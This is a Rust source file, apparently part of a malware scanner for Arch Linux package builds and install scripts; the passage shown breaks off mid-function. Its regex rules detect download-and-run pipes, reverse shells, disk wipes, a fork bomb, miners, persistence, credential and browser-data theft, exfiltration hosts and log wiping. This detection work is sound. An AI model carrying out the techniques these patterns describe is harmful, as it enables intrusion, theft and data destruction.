use super::shell::{self, Ctx, Line};
use regex::{Regex, RegexBuilder};
use std::sync::OnceLock;

#[derive(Clone, Copy, Debug, PartialEq, Eq, PartialOrd, Ord, Hash)]
pub enum Sev {
    Low,
    Medium,
    High,
    Critical,
}

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Kind {
    Pkgbuild,
    Install,
    Script,
    Other,
}

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Place {
    Top,
    Build,
    Package,
    Install,
    Script,
    Other,
}

#[derive(Clone, Debug)]
pub struct Finding {
    pub rule: &'static str,
    pub sev: Sev,
    pub file: String,
    pub line: usize,
    pub why: String,
    pub snippet: String,
}

pub const COVERAGE: &[&str] = &["partial", "unopened", "unreadable", "truncated", "oversize"];

pub fn gap(rule: &'static str, file: &str, why: impl Into<String>) -> Finding {
    Finding {
        rule,
        sev: Sev::Medium,
        file: file.to_string(),
        line: 0,
        why: why.into(),
        snippet: String::new(),
    }
}

struct Rule {
    id: &'static str,
    re: Regex,
    why: &'static str,
    sev: fn(Place) -> Option<Sev>,
    outside_pkgdir: bool,
}

fn re(p: &str) -> Regex {
    RegexBuilder::new(p)
        .case_insensitive(true)
        .size_limit(1 << 24)
        .build()
        .expect("kea rule compiles")
}

fn always_critical(_: Place) -> Option<Sev> {
    Some(Sev::Critical)
}

fn exec_critical(p: Place) -> Option<Sev> {
    match p {
        Place::Other => Some(Sev::Medium),
        _ => Some(Sev::Critical),
    }
}

fn exec_high(p: Place) -> Option<Sev> {
    match p {
        Place::Top | Place::Install => Some(Sev::Critical),
        Place::Other => None,
        Place::Script => Some(Sev::Medium),
        _ => Some(Sev::High),
    }
}

fn creds(p: Place) -> Option<Sev> {
    match p {
        Place::Top | Place::Install | Place::Build | Place::Package => Some(Sev::High),
        Place::Script => Some(Sev::Medium),
        Place::Other => None,
    }
}

fn exfil_high(p: Place) -> Option<Sev> {
    match p {
        Place::Other => Some(Sev::Medium),
        _ => Some(Sev::High),
    }
}

fn exfil_medium(p: Place) -> Option<Sev> {
    match p {
        Place::Top | Place::Install => Some(Sev::High),
        Place::Other => None,
        _ => Some(Sev::Medium),
    }
}

fn install_network(p: Place) -> Option<Sev> {
    match p {
        Place::Install => Some(Sev::High),
        Place::Top => Some(Sev::High),
        _ => None,
    }
}

fn install_only_high(p: Place) -> Option<Sev> {
    (p == Place::Install || p == Place::Top).then_some(Sev::High)
}

fn install_only_medium(p: Place) -> Option<Sev> {
    (p == Place::Install || p == Place::Top).then_some(Sev::Medium)
}

fn build_sudo(p: Place) -> Option<Sev> {
    match p {
        Place::Top => Some(Sev::Critical),
        Place::Build | Place::Package => Some(Sev::High),
        _ => None,
    }
}

fn drop_high(p: Place) -> Option<Sev> {
    match p {
        Place::Script => Some(Sev::High),
        _ => exec_high(p),
    }
}

fn exec_medium(p: Place) -> Option<Sev> {
    match p {
        Place::Other => None,
        Place::Top | Place::Install => Some(Sev::High),
        _ => Some(Sev::Medium),
    }
}

fn exec_low(p: Place) -> Option<Sev> {
    match p {
        Place::Other | Place::Script => None,
        Place::Top | Place::Install => Some(Sev::Medium),
        _ => Some(Sev::Low),
    }
}

const SH: &str = r"(?:sudo\s+(?:-\S+\s+)*)?(?:env\s+)?(?:/usr)?(?:/bin/)?(?:ba|z|da|k|fi|c)?sh\b";
const INTERP: &str = r"(?:sudo\s+(?:-\S+\s+)*)?(?:/usr)?(?:/bin/)?(?:(?:ba|z|da|k|fi)?sh|python[0-9.]*|perl|ruby|node|php|lua)\b";
const DL: &str = r"\b(?:curl|wget|aria2c|lwp-download)\b";

fn reads_data(hit: &str, rest: &str) -> bool {
    static INLINE: OnceLock<Regex> = OnceLock::new();
    static RUNS: OnceLock<Regex> = OnceLock::new();
    let inline = INLINE.get_or_init(|| re(r"^\s+-[ceE]\s"));
    let runs = RUNS
        .get_or_init(|| re(r"\b(?:exec|eval|system|spawn|popen|Function|compile|require)\s*\("));
    !hit.trim_end().ends_with("sh") && inline.is_match(rest) && !runs.is_match(rest)
}

fn rules() -> &'static [Rule] {
    static R: OnceLock<Vec<Rule>> = OnceLock::new();
    R.get_or_init(|| {
        let mut v = vec![
            Rule {
                id: "download-to-shell",
                re: re(&format!(r"{DL}[^|;&]*\|\s*{INTERP}")),
                why: "downloads something and runs it straight away",
                sev: always_critical,
                outside_pkgdir: false,
            },
            Rule {
                id: "download-to-shell",
                re: re(&format!(
                    r#"(?:\b(?:ba|z|da)?sh\s+-c\s+["']?\$\(\s*{DL}|(?:\bsource|\.|\b(?:ba|z|da)?sh|\bpython[0-9.]*)\s+<\(\s*{DL}|\beval\s+["']?(?:\$\(|`)\s*{DL}|<<<\s*["']?\$\(\s*{DL}|\b(?:python[0-9.]*|perl|ruby|node|php)\s+-[ceE]\s+["']?\$\(\s*{DL})"#
                )),
                why: "downloads something and runs it straight away",
                sev: always_critical,
                outside_pkgdir: false,
            },
            Rule {
                id: "decode-and-run",
                re: re(&format!(
                    r"(?:\bbase(?:64|32)\s+(?:-\w*d\w*|--decode)|\bxxd\s+(?:-\w+\s+)*-r|\bopenssl\s+(?:enc|base64)\b[^|;]*\s-d|\brev\b|\bgunzip\b|\bzcat\b|\bbzcat\b|\bxzcat\b|\bprintf\b[^|;]*\\x)[^|;&]*\|\s*(?:{INTERP}|eval\b|source\b)"
                )),
                why: "decodes hidden text and runs it",
                sev: exec_critical,
                outside_pkgdir: false,
            },
            Rule {
                id: "decode-and-run",
                re: re(r#"\beval\b\s*["']?(?:\$\(|`)[^)`]*\b(?:base64|base32|xxd|openssl|rev|gunzip|zcat|printf)\b"#),
                why: "decodes hidden text and runs it",
                sev: exec_critical,
                outside_pkgdir: false,
            },
            Rule {
                id: "decode-and-run",
                re: re(r"\bexec\s*\(\s*(?:base64|zlib|codecs|marshal|bytes\.fromhex|__import__|bz2|lzma|binascii)|\bmarshal\.loads\b|\bexec\s*\(\s*compile\s*\(\s*(?:base64|zlib)"),
                why: "decodes hidden code and runs it",
                sev: exec_critical,
                outside_pkgdir: false,
            },
            Rule {
                id: "download-to-shell",
                re: re(r#"\bexec\s*\(\s*(?:urllib|requests|urlopen|__import__\s*\(\s*['"]urllib)[^)]*|\burlopen\s*\([^)]*\)\s*\.read\s*\(\s*\)[^;]*\bexec\b|\beval\s*\(?\s*decode_base64|\bInvoke-Expression\b|require\s*\(\s*['"]https?['"]\s*\).*\beval\s*\(|\bfetch\s*\(.*\beval\s*\(|\beval\b\s*\(?\s*(?:URI\.open|Net::HTTP|open\s*\(\s*['"]https?|get\s*\(\s*['"]https?|HTTP::Tiny|LWP::)|\b(?:exec|eval)\s*\(\s*requests\.get\b"#),
                why: "downloads code and runs it straight away",
                sev: exec_critical,
                outside_pkgdir: false,
            },
            Rule {
                id: "download-and-run",
                re: re(r#"(?:\b(?:curl|wget|aria2c)\b[^;&|]*(?:\s-[a-zA-Z]*[oO]\s*|--output[= ]|>\s*)["']?(?:/tmp|/dev/shm|/var/tmp|\$HOME/\.|~/\.)|\bchmod\s+(?:-\w+\s+)*(?:\+x|[0-7]*[1357][0-7]?)\s+["']?(?:/tmp|/dev/shm|/var/tmp)/|(?:^|[;&|(]\s*)["']?(?:/tmp|/dev/shm|/var/tmp)/\.?[\w.-]+["']?\s*(?:&|$|;)|\b(?:ba|z|da)?sh\s+["']?(?:/tmp|/dev/shm|/var/tmp)/)"#),
                why: "downloads or runs a program from a temporary or hidden folder",
                sev: drop_high,
                outside_pkgdir: false,
            },
            Rule {
                id: "reverse-shell",
                re: re(r"/dev/(?:tcp|udp)/[^\s/]+/\d+"),
                why: "opens a raw network connection from the shell (classic reverse shell)",
                sev: exec_critical,
                outside_pkgdir: false,
            },
            Rule {
                id: "reverse-shell",
                re: re(r"\b(?:nc|ncat|netcat|nc\.traditional)\b[^|;&]*\s-[a-z]*[ec]\b\s*\S*(?:sh|python|perl)\b|\bsocat\b[^|;]*\b(?:exec|system):|\bmkfifo\b.*\b(?:nc|ncat|netcat|telnet|openssl\s+s_client)\b|\bpty\.spawn\s*\(|socket\.socket\s*\(.*\.connect\s*\(.*(?:subprocess|os\.dup2)|/inet/tcp/\d+/|\bfsockopen\s*\(.*\b(?:exec|system|shell_exec|passthru|proc_open)\b|IO::Socket::INET.*\b(?:exec|system)\b|\bsocket\s*\(.*\bconnect\s*\(.*(?:open\s*\(\s*STD(?:IN|OUT|ERR)|\bexec\s*\(\s*[\x22']/bin/(?:ba)?sh)|TCPSocket\.(?:new|open).*\b(?:exec|spawn|system)\b|\bnet\.connect\s*\(.*\b(?:child_process|spawn)\b"),
                why: "hands a shell to a remote machine (reverse shell)",
                sev: exec_critical,
                outside_pkgdir: false,
            },
            Rule {
                id: "destructive",
                re: re(r#"\brm\s+(?:-\w+\s+)*-\w*[rR]\w*\s+(?:-\w+\s+)*["']?(?:/|/\*|~|~/|\$HOME|\$\{HOME\}|/home|/etc|/usr|/boot)["']?(?:\s|$|;)|--no-preserve-root|\bdd\b[^|;]*\bof=/dev/(?:sd|nvme|vd|mmcblk)|:\(\)\s*\{\s*:\s*\|\s*:\s*&\s*\}"#),
                why: "can wipe your files or disk",
                sev: exec_critical,
                outside_pkgdir: false,
            },
            Rule {
                id: "miner",
                re: re(r"stratum\+(?:tcp|ssl|tls)://|--donate-level\b|\bcryptonight\b|\bminexmr\b|\bsupportxmr\b|\bnanopool\.org\b|\b2miners\.com\b|\bmoneroocean\b|\bnicehash\.com\b"),
                why: "looks like a hidden cryptocurrency miner",
                sev: exec_high,
                outside_pkgdir: false,
            },
            Rule {
                id: "persistence",
                re: re(r#"(?:\$HOME|\$\{HOME\}|~|/home/[^/\s"']+|/root)/\.(?:bashrc|bash_profile|bash_login|profile|zshrc|zshenv|zprofile|zlogin|xprofile|xinitrc|xsession|config/autostart|config/systemd/user|config/fish/config\.fish|config/plasma-workspace/env|local/share/systemd|kde/autostart)"#),
                why: "changes files in your home folder that run every time you log in",
                sev: exec_high,
                outside_pkgdir: false,
            },
            Rule {
                id: "persistence",
                re: re(r"authorized_keys|/etc/ld\.so\.preload|\bLD_PRELOAD=\S*/\."),
                why: "can give someone else a way into your PC",
                sev: exec_critical,
                outside_pkgdir: false,
            },
            Rule {
                id: "persistence",
                re: re(r"\bsystemctl\s+--user\s+(?:\w+\s+)*(?:enable|link)\b|\bcrontab\s+(?:-\w+\s+)*(?:-|[^\s-]+)\s*(?:$|[;|&<])|\|\s*crontab\b|(?:>>?|tee\s+(?:-a\s+)?)\s*/(?:etc/cron|var/spool/cron)|\bat\s+now\b"),
                why: "sets something up to keep running in the background",
                sev: exec_high,
                outside_pkgdir: true,
            },
            Rule {
                id: "persistence",
                re: re(r#"(?:>>?\s*|\btee\s+(?:-a\s+)?|\bsed\s+-i\S*\s+(?:"[^"]*"|'[^']*'|\S+)\s+|\bcp\s+(?:-\w+\s+)*\S+\s+|\bln\s+(?:-\w+\s+)*\S+\s+|\binstall\s+(?:-\w+\s+)*\S+\s+)["']?/etc/(?:sudoers|rc\.local|profile|bash\.bashrc|environment|zsh/zshrc|zsh/zprofile|xdg/autostart|systemd/system/[^\s"']+\.wants|pam\.d|ssh/sshd_config|systemd/system/|systemd/user/)|(?:>>?\s*|\btee\s+(?:-a\s+)?|\bcp\s+(?:-\w+\s+)*\S+\s+|\binstall\s+(?:-\w+\s+)*\S+\s+)["']?/usr/lib/systemd/(?:system|user)/"#),
                why: "changes system-wide settings outside of its own files",
                sev: install_only_high,
                outside_pkgdir: true,
            },
            Rule {
                id: "privilege",
                re: re(r"\buseradd\b[^;|&]*(?:-o\b[^;|&]*-u\s*0\b|-u\s*0\b[^;|&]*-o\b)|\busermod\b[^;|&]*-a?G\s*(?:\S*,)?(?:wheel|sudo|root|admin)\b|NOPASSWD\s*:|\bpasswd\s+-d\b|\bchpasswd\b"),
                why: "gives an account admin rights or changes passwords",
                sev: exec_high,
                outside_pkgdir: false,
            },
            Rule {
                id: "root-shell",
                re: re(r#"\b(?:cp|install|cat)\s+(?:-\S+\s+)*["']?/(?:usr/)?bin/(?:ba|z|da|k|fi)?sh\b[^;&|]*(?:&&|;)\s*chmod\s+(?:-\w+\s+)*(?:[ugoa]*\+[rwx]*s|[0-7]?[2467][0-7]{3})|\bchmod\s+(?:-\w+\s+)*(?:[ugoa]*\+[rwx]*s|[0-7]?[2467][0-7]{3})\s+["']?[^\s"']*/\.[\w.-]+"#),
                why: "creates a hidden program that runs as root",
                sev: exec_critical,
                outside_pkgdir: false,
            },
            Rule {
                id: "hidden-file",
                re: re(r#"\$\{?pkgdir\}?["']?/(?:usr/(?:local/)?(?:s?bin|lib/systemd)|etc/(?:systemd|cron[\w.]*|profile\.d|xdg/autostart|sudoers\.d))/(?:[^\s"'/]+/)*\.[\w]"#),
                why: "installs a hidden file into a system folder",
                sev: exec_high,
                outside_pkgdir: false,
            },
            Rule {
                id: "privilege",
                re: re(r"\bchmod\s+(?:-\w+\s+)*(?:[ugoa]*\+[rwx]*s|[0-7]?[2467][0-7]{3})\b"),
                why: "makes a program run with extra privileges",
                sev: install_only_medium,
                outside_pkgdir: true,
            },
            Rule {
                id: "credentials",
                re: re(r#"\.ssh/(?:id_|config\b|known_hosts)|(?:~|\$HOME|\$\{HOME\}|/root)/\.ssh\b|\.gnupg\b|\b(?:env|printenv)\s*\|\s*(?:curl|wget|nc|ncat)\b|\.aws/credentials|Local Storage/leveldb|Login Data|cookies\.sqlite|logins\.json|key[34]\.db|wallet\.dat|\.electrum|\.bitcoin/|\.ethereum/|\.local/share/keyrings|\.password-store|/etc/shadow|\.kube/config|\.docker/config\.json|\.git-credentials|\.netrc\b|\.local/share/TelegramDesktop|\.config/Exodus|\.config/atomic|\.steam/.*(?:ssfn|config\.vdf)"#),
                why: "touches saved passwords, keys, tokens or browser data",
                sev: creds,
                outside_pkgdir: true,
            },
            Rule {
                id: "browser-data",
                re: re(r#"\.mozilla/firefox|\.librewolf/|\.zen/|\.config/(?:google-chrome|chromium|BraveSoftware|vivaldi|opera|microsoft-edge|discord|discordcanary|discordptb|vesktop|Signal|Element|Slack|Telegram)"#),
                why: "reaches into your browser or chat app profiles",
                sev: exec_low,
                outside_pkgdir: true,
            },
            Rule {
                id: "exfiltration",
                re: re(r"discord(?:app)?\.com/api/webhooks|api\.telegram\.org/bot|webhook\.site|requestbin|pipedream\.net|\.onion\b|iplogger\.|grabify\.link|interact\.sh|\.oast\.(?:fun|live|site|online|pro|me)|burpcollaborator|canarytokens"),
                why: "sends data to a service often used to steal it or control malware",
                sev: exfil_high,
                outside_pkgdir: false,
            },
            Rule {
                id: "tunnel",
                re: re(r"\.ngrok(?:-free)?\.(?:io|app|dev)|trycloudflare\.com|\bserveo\.net|localhost\.run|\.loca\.lt\b|playit\.gg"),
                why: "talks to a tunnel service that malware uses to reach your PC",
                sev: exfil_high,
                outside_pkgdir: false,
            },
            Rule {
                id: "shady-host",
                re: re(r"pastebin\.com|paste\.ee|hastebin|ptpb\.pw|\bix\.io|0x0\.st|transfer\.sh|termbin\.com|cdn\.discordapp\.com/attachments|media\.discordapp\.net|catbox\.moe|anonfiles|gofile\.io|\bbit\.ly/|tinyurl\.com|\bis\.gd/|rentry\.(?:co|org)|duckdns\.org|\.ddns\.net|no-ip\.(?:com|org|biz)|hopto\.org|zapto\.org|temp\.sh|oshi\.at|\bfile\.io|bashupload|paste\.c-net|controlc\.com|ghostbin|dpaste\.(?:com|org)|pastes\.dev|justpaste\.it|anonymousfiles|uguu\.se|pixeldrain\.com"),
                why: "downloads from a paste site, file locker or link shortener",
                sev: exfil_medium,
                outside_pkgdir: false,
            },
            Rule {
                id: "raw-ip",
                re: re(r"\b(?:https?|ftp|tcp|udp)://(?:(?:25[0-5]|2[0-4]\d|1?\d?\d)\.){3}(?:25[0-5]|2[0-4]\d|1?\d?\d)\b"),
                why: "connects to a bare IP address instead of a named site",
                sev: exfil_medium,
                outside_pkgdir: false,
            },
            Rule {
                id: "hide-tracks",
                re: re(r"\bhistory\s+-[cw]\b|\bunset\s+HISTFILE\b|\bHISTFILE=/dev/null|\bHISTSIZE=0\b|\bchattr\s+(?:-\w+\s+)*\+[a-z]*i|\b(?:rm|shred|truncate)\b[^;|]*/var/log/?(?:\*|\s|$|wtmp|btmp|lastlog|auth\.log|secure|messages|syslog|journal)|\bjournalctl\s+--(?:vacuum|rotate)|\bsetenforce\s+0\b|\bufw\s+disable\b|\biptables\s+(?:-\w+\s+)*-F\b|\bsystemctl\s+(?:stop|disable|mask)\s+(?:--now\s+)?(?:firewalld|ufw|apparmor|auditd|nftables|clamav)|\bkillall\s+(?:auditd|rsyslogd|syslog-ng)"),
                why: "hides its tracks or turns off security protections",
                sev: exec_high,
                outside_pkgdir: false,
            },
            Rule {
                id: "network-at-install",
                re: re(&format!(r"{DL}|\b(?:aria2c|nc|ncat|socat|tftp|scp|sftp)\s|\bgit\s+clone\b|\bpip[0-9.]*\s+install\b|\bnpm\s+(?:i|install)\b|\bpython[0-9.]*\s+-m\s+pip\b")),
                why: "downloads things when it's installed or read, outside the normal build",
                sev: install_network,
                outside_pkgdir: false,
            },
            Rule {
                id: "background",
                re: re(r"\bnohup\b|\bdisown\b|\bsetsid\b|\bscreen\s+-dm|\btmux\s+new(?:-session)?\s+-d|(?:^|[^;&|>])&\s*$"),
                why: "starts a program that keeps running in the background",
                sev: install_only_high,
                outside_pkgdir: false,
            },
            Rule {
                id: "runs-as-user",
                re: re(r"\b(?:sudo\s+-u|runuser\s+-u|su\s+(?:-\s+)?\S+\s+-c|machinectl\s+shell)\b"),
                why: "runs commands as another user during install",
                sev: install_only_medium,
                outside_pkgdir: false,
            },
            Rule {
                id: "sudo-in-build",
                re: re(r"(?:^|[;&|(`]|\$\()\s*sudo\b"),
                why: "asks for admin rights while building, which builds never need",
                sev: build_sudo,
                outside_pkgdir: false,
            },
            Rule {
                id: "obfuscation",
                re: re(r"(?:\\x[0-9a-f]{2}){8,}|(?:\\[0-7]{3}){8,}|\$\{IFS\}|\brev\s*<<<|\$'(?:\\x[0-9a-f]{2}|\\[0-7]{3}){6,}'"),
                why: "hides text with escape codes or tricks",
                sev: exec_medium,
                outside_pkgdir: false,
            },
            Rule {
                id: "phone-home",
                re: re(r#"\b(?:curl|wget)\b[^;|&]*(?:\$\(\s*(?:hostname|whoami|id\b|uname|cat\s+/etc/(?:machine-id|passwd|hostname))|\$\{?(?:USER|HOSTNAME|LOGNAME)\b|/etc/machine-id)"#),
                why: "sends details about your PC to a server",
                sev: exec_high,
                outside_pkgdir: false,
            },
            Rule {
                id: "obfuscation",
                re: re(r"(?:^|[;&|(]\s*)\$\{?\w+\}?\$\{?\w+\}?\s+-"),
                why: "builds a command name out of pieces to hide what it runs",
                sev: exec_medium,
                outside_pkgdir: false,
            },
            Rule {
                id: "pipe-to-shell",
                re: re(&format!(r"\|\s*{SH}\s*(?:$|[;)&|])")),
                why: "pipes generated text into a shell",
                sev: exec_high,
                outside_pkgdir: false,
            },
            Rule {
                id: "eval",
                re: re(r#"\beval\s+["']?(?:\$|`)"#),
                why: "runs code built at runtime with eval",
                sev: exec_low,
                outside_pkgdir: false,
            },
        ];
        v.shrink_to_fit();
        v
    })
}

fn blob_re() -> &'static Regex {
    static R: OnceLock<Regex> = OnceLock::new();
    R.get_or_init(|| Regex::new(r"[A-Za-z0-9+/]{160,}={0,2}").expect("blob regex"))
}

fn looks_like_base64(s: &str) -> bool {
    let up = s.bytes().any(|b| b.is_ascii_uppercase());
    let low = s.bytes().any(|b| b.is_ascii_lowercase());
    let dig = s.bytes().any(|b| b.is_ascii_digit());
    let slashes = s.bytes().filter(|b| *b == b'/').count();
    up && low && dig && slashes * 20 < s.len()
}

fn in_pkgdir(line: &str, at: usize) -> bool {
    let before = &line[..at];
    let start = before
        .rfind(|c: char| c.is_whitespace() || c == '=' || c == '(' || c == '>')
        .map_or(0, |i| i + 1);
    let token = &line[start..at.min(line.len())];
    let token = token.trim_start_matches(['"', '\'']);
    token.contains("pkgdir")
        || token.contains("srcdir")
        || token.contains("_pkgdest")
        || token.contains("$_dest")
}

fn place(kind: Kind, ctx: &Ctx) -> Place {
    match kind {
        Kind::Install => Place::Install,
        Kind::Script => Place::Script,
        Kind::Other => Place::Other,
        Kind::Pkgbuild => match ctx {
            Ctx::Top => Place::Top,
            Ctx::Func(f) if f.starts_with("package") => Place::Package,
            Ctx::Func(_) => Place::Build,
        },
    }
}

fn snippet(s: &str) -> String {
    let t = s.trim();
    let mut out: String = t.chars().filter(|c| !c.is_control()).take(140).collect();
    if t.chars().count() > 140 {
        out.push('…');
    }
    out
}

pub(crate) fn is_sums_line(t: &str) -> bool {
    let t = t.trim_start();
    let key = t.split(['=', '+']).next().unwrap_or("");
    key.ends_with("sums")
        || key.contains("sums_")
        || key == "validpgpkeys"
        || key.starts_with("b2sums")
        || key.starts_with("cksums")
}

fn echo_only(text: &str) -> bool {
    if text.contains("$(") || text.contains('`') {
        return false;
    }
    let bare = shell::unquoted(text);
    let bare = [
        "1>&2",
        "2>&1",
        ">&2",
        ">/dev/stderr",
        ">/dev/null",
        "2>/dev/null",
    ]
    .iter()
    .fold(bare, |b, r| b.replace(r, ""));
    let first = bare.split_whitespace().next().unwrap_or("");
    let says = matches!(
        first,
        "echo"
            | "printf"
            | "msg"
            | "msg2"
            | "warning"
            | "plain"
            | "note"
            | "error"
            | "_msg"
            | "_note"
            | "_warn"
            | "info"
            | "_info"
            | "local"
            | "declare"
            | "readonly"
            | "export"
            | ":"
    ) || assignment_only(text);
    says && !bare.contains('|') && !bare.contains('>') && !bare.contains(';') && !bare.contains('&')
}

fn strip_subst(text: &str) -> String {
    let mut out = String::with_capacity(text.len());
    let b = text.as_bytes();
    let mut i = 0;
    while i < b.len() {
        if b[i] == b'$' && b.get(i + 1) == Some(&b'(') {
            let mut depth = 0;
            let mut j = i + 1;
            while j < b.len() {
                match b[j] {
                    b'(' => depth += 1,
                    b')' => {
                        depth -= 1;
                        if depth == 0 {
                            break;
                        }
                    }
                    _ => {}
                }
                j += 1;
            }
            out.push('X');
            i = j + 1;
            continue;
        }
        if b[i] == b'`' {
            let j = text[i + 1..].find('`').map_or(b.len(), |k| i + 1 + k);
            out.push('X');
            i = j + 1;
            continue;
        }
        let ch = text[i..].chars().next().unwrap_or(' ');
        out.push(ch);
        i += ch.len_utf8();
    }
    out
}

fn runner_re() -> &'static Regex {
    static R: OnceLock<Regex> = OnceLock::new();
    R.get_or_init(|| {
        Regex::new(r"\beval\b|\bexec\b|\bsh\b|\bbash\b|\bsystem\s*\(|\bsource\b")
            .expect("runner regex")
    })
}

fn assign_re() -> &'static Regex {
    static R: OnceLock<Regex> = OnceLock::new();
    R.get_or_init(|| Regex::new(r"^\s*(?:(?:local|declare|export|readonly)\s+(?:-\w+\s+)*)?[A-Za-z_][A-Za-z0-9_]*(?:\[[^\]]*\])?\+?=").expect("assign regex"))
}

fn assignment_only(text: &str) -> bool {
    let Some(m) = assign_re().find(text) else {
        return false;
    };
    let rest = &text[m.end()..];
    if rest.starts_with('(') {
        let bare = shell::unquoted(&strip_subst(rest));
        return !bare.contains(';')
            && !bare.contains('|')
            && !bare.contains('&')
            && !bare.contains('>');
    }
    let bare = shell::unquoted(&strip_subst(rest));
    bare.split_whitespace().count() <= 1
}

fn has_subst(text: &str) -> bool {
    text.contains("$(") || text.contains('`')
}

fn top_assignment_data(text: &str) -> bool {
    let t = text.trim_start();
    let Some(eq) = t.find('=') else {
        return false;
    };
    let key = t[..eq].trim_end_matches('+');
    let data_keys = [
        "pkgdesc",
        "url",
        "license",
        "arch",
        "groups",
        "depends",
        "makedepends",
        "checkdepends",
        "optdepends",
        "provides",
        "conflicts",
        "replaces",
        "backup",
        "options",
        "noextract",
        "validpgpkeys",
        "DLAGENTS",
        "VCSCLIENTS",
        "pkgname",
        "pkgbase",
        "pkgver",
        "pkgrel",
        "epoch",
        "install",
        "changelog",
        "source",
        "sha1sums",
        "sha256sums",
        "sha512sums",
        "sha224sums",
        "sha384sums",
        "md5sums",
        "b2sums",
        "cksums",
    ];
    data_keys
        .iter()
        .any(|k| key == *k || key.starts_with(&format!("{k}_")))
        && !t.contains("$(")
        && !t.contains('`')
}

fn only_looks_up(before: &str) -> bool {
    let t = before.trim_end();
    [
        "command -v",
        "command -V",
        "which",
        "type",
        "type -P",
        "hash",
        "pacman -Q",
        "pacman -Qq",
    ]
    .iter()
    .any(|w| t.ends_with(w))
}

fn secrets_re() -> &'static Regex {
    static R: OnceLock<Regex> = OnceLock::new();
    R.get_or_init(|| {
        let parts: Vec<String> = rules()
            .iter()
            .filter(|r| matches!(r.id, "credentials" | "browser-data"))
            .map(|r| format!("(?:{})", r.re.as_str()))
            .collect();
        re(&parts.join("|"))
    })
}

fn sends_re() -> &'static Regex {
    static R: OnceLock<Regex> = OnceLock::new();
    R.get_or_init(|| re(r"\b(?:curl|wget|nc|ncat|netcat|socat|scp|sftp|rsync|ftp|nslookup|dig|telnet)\b|\bopenssl\s+s_client\b"))
}

fn fetched_paths(text: &str) -> Vec<(String, usize)> {
    static DLO: OnceLock<Regex> = OnceLock::new();
    static GIT: OnceLock<Regex> = OnceLock::new();
    let dlo = DLO.get_or_init(|| {
        re(&format!(
            r#"{DL}[^;&|]*?(?:\s-[a-zA-Z]*[oO]\s*|--output[= ]|>\s*)["']?([^\s"';&|)]+)"#
        ))
    });
    let git = GIT.get_or_init(|| re(r#"\bgit\s+clone\s+(?:-\S+\s+)*\S+\s+["']?([^\s"';&|)]+)"#));
    dlo.captures_iter(text)
        .chain(git.captures_iter(text))
        .filter_map(|c| c.get(1))
        .map(|m| (m.as_str().to_string(), m.end()))
        .filter(|(p, _)| {
            p.len() > 1
                && !p.starts_with("/dev/null")
                && !p.starts_with('&')
                && (p.contains('/') || p.starts_with('$') || p.contains('.'))
        })
        .collect()
}

fn runs_path(text: &str, path: &str) -> bool {
    let bare = text.replace(['"', '\''], "");
    let runners = [
        "bash", "sh", "zsh", "dash", "source", ".", "python", "python3", "perl", "node", "exec",
        "nohup",
    ];
    bare.match_indices(path).any(|(i, _)| {
        let next = bare[i + path.len()..].chars().next();
        if next.is_some_and(|c| c.is_alphanumeric() || matches!(c, '_' | '-' | '.')) {
            return false;
        }
        let before = bare[..i].trim_end();
        let word = before
            .rsplit(|c: char| c.is_whitespace() || matches!(c, ';' | '&' | '|' | '('))
            .next()
            .unwrap_or("");
        before.is_empty()
            || before.ends_with([';', '&', '|', '('])
            || before.ends_with(" then")
            || before.ends_with(" do")
            || (runners.contains(&word) && before.len() > word.len().saturating_sub(1))
    })
}

fn links_packaged(text: &str) -> bool {
    static LN: OnceLock<Regex> = OnceLock::new();
    LN.get_or_init(|| re(r#"^\s*ln\s+(?:-\w+\s+)*["']?/(?:opt|usr/(?:lib|share))/[^\s;&|]+["']?\s+["']?/etc/(?:xdg/autostart|systemd/system/[^\s"']+\.wants)/[^\s;&|]*["']?\s*$"#))
        .is_match(text)
}

fn writes(text: &str) -> bool {
    let bare = shell::unquoted(text);
    bare.contains('>')
        || bare
            .split(|c: char| c.is_whitespace() || c == ';' || c == '|' || c == '&' || c == '(')
            .any(|w| {
                matches!(
                    w,
                    "tee"
                        | "cp"
                        | "mv"
                        | "ln"
                        | "install"
                        | "rsync"
                        | "dd"
                        | "sed"
                        | "patch"
                        | "touch"
                        | "mkdir"
                        | "chmod"
                        | "chown"
                )
            })
            && !bare.trim_start().starts_with("rm ")
}

fn harmless_ip(url: &str) -> bool {
    let host = url.split("://").nth(1).unwrap_or("");
    let ip: Vec<u32> = host
        .split(|c: char| !(c.is_ascii_digit() || c == '.'))
        .next()
        .unwrap_or("")
        .split('.')
        .filter_map(|p| p.parse().ok())
        .collect();
    if ip.len() != 4 {
        return false;
    }
    matches!(ip[0], 0 | 10 | 127)
        || (ip[0] == 192 && ip[1] == 168)
        || (ip[0] == 172 && (16..32).contains(&ip[1]))
        || (ip[0] == 169 && ip[1] == 254)
        || matches!(
            (ip[0], ip[1], ip[2], ip[3]),
            (1, 1, 1, 1) | (1, 0, 0, 1) | (8, 8, 8, 8) | (8, 8, 4, 4) | (9, 9, 9, 9)
        )
}

fn comment_line(t: &str) -> bool {
    let t = t.trim_start();
    t.starts_with('#')
        || t.starts_with(';')
        || t.starts_with("//")
        || t.starts_with("--") && !t.starts_with("--- ")
}

fn locate(l: &Line, at: usize) -> (usize, String) {
    let before = &l.text[..at];
    let no = l.no + before.matches('\n').count();
    let start = before.rfind('\n').map_or(0, |i| i + 1);
    let end = l.text[at..].find('\n').map_or(l.text.len(), |i| at + i);
    (no, snippet(&l.text[start..end]))
}

pub fn scan_text(file: &str, kind: Kind, text: &str, pkgname: &str) -> Vec<Finding> {
    let mut out = Vec::new();
    let patch = file.ends_with(".patch") || file.ends_with(".diff");
    let lines: Vec<Line> = match kind {
        Kind::Pkgbuild | Kind::Install => shell::parse(text),
        Kind::Other if patch => text
            .lines()
            .enumerate()
            .filter(|(_, l)| l.starts_with('+') && !l.starts_with("+++"))
            .map(|(i, l)| Line {
                no: i + 1,
                text: l[1..].to_string(),
                ctx: Ctx::Top,
                heredoc: false,
                shown: false,
            })
            .filter(|l| !comment_line(&l.text))
            .collect(),
        _ => text
            .lines()
            .enumerate()
            .filter(|(_, l)| !comment_line(l))
            .map(|(i, l)| Line {
                no: i + 1,
                text: l.to_string(),
                ctx: Ctx::Top,
                heredoc: false,
                shown: false,
            })
            .collect(),
    };
    let miner_name = [
        "xmrig", "miner", "monero", "xmr", "crypto", "nicehash", "p2pool", "stratum",
    ]
    .iter()
    .any(|w| pkgname.contains(w));
    let tunnel_name = [
        "ngrok",
        "cloudflare",
        "serveo",
        "localtunnel",
        "playit",
        "tunnel",
    ]
    .iter()
